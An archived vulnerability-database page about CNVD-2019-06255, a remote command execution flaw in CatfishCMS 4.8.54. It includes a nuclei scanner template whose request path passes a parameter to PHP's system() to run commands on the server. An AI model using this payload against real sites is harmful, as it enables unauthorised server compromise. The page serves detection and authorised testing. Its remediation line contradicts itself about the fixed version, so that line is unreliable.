---
title: 'CNVD-2019-06255: CatfishCMS - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: CatfishCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2019/CNVD-2019-06255.yaml
biupoc_url: https://poc.biu.life/ti/vGdBg3pM4bWciQvTR6GbkfRIJB2kHaBA8V-DV0rdttMvwmt_3X56xFtQuyiK2VVvlepcMh5Da9Kn_dCcc2Jp3r2nKu1s8ARHcWO9LwmX
references:
- https://s4e.io/tools/catfishcms-remote-code-execution-cnvd-2019-06255
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2019/CNVD-2019-06255.yaml
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2019-06255.yaml
- https://github.com/ping-0day/templates/blob/main/CNVD-2019-06255.yaml
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/CatfishCMS/%EF%BC%88CNVD-2019-06255%EF%BC%89CatfishCMS%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C/
- https://avd.aliyun.com/detail?id=AVD-2021-906290
- https://www.i-monero.com/down/www.0-sec.org/0day/CatfishCMS/CatfishCMS%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.html
---

# CNVD-2019-06255: CatfishCMS - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vGdBg3pM4bWciQvTR6GbkfRIJB2kHaBA8V-DV0rdttMvwmt_3X56xFtQuyiK2VVvlepcMh5Da9Kn_dCcc2Jp3r2nKu1s8ARHcWO9LwmX) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CatfishCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CatfishCMS 4.8.54 contains a remote command execution vulnerability in the "method" parameter.

## PoC

```yaml
id: CNVD-2019-06255

info:
  name: CatfishCMS - Remote Command Execution
  author: Lark-Lab
  severity: critical
  description: |
    CatfishCMS 4.8.54 contains a remote command execution vulnerability in the "method" parameter.
  remediation: Upgrade to CatfishCMS version 4.8.54 or later.
  reference:
    - https://its401.com/article/yun2diao/91344725
    - https://github.com/xwlrbh/Catfish/issues/4
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 2
  tags: cnvd,cnvd2019,rce,catfishcms,vuln
flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        internal: true
        words:
          - 'content="Catfish CMS'

  - method: GET
    path:
      - "{{BaseURL}}/s=set&_method=__construct&method=*&filter[]=system"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'OS'
          - 'PATH'
          - 'SHELL'
          - 'USER'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402200bb88a78ef06722f43bbe1a1157a1ae7d17bac371f2a1abc12d2902ab5e977ec022070adc044cb4038e6d63456af8c7a9b62766ac6709ebe29db1ac6e34e90813636:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2019-06255-catfishcms-remote-command-execution.yaml`](../../pocs/2025/2025_cnvd-2019-06255-catfishcms-remote-command-execution.yaml)


## 参考链接

- https://s4e.io/tools/catfishcms-remote-code-execution-cnvd-2019-06255
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2019/CNVD-2019-06255.yaml
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2019-06255.yaml
- https://github.com/ping-0day/templates/blob/main/CNVD-2019-06255.yaml
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/CatfishCMS/%EF%BC%88CNVD-2019-06255%EF%BC%89CatfishCMS%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C/
- https://avd.aliyun.com/detail?id=AVD-2021-906290
- https://www.i-monero.com/down/www.0-sec.org/0day/CatfishCMS/CatfishCMS%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.html
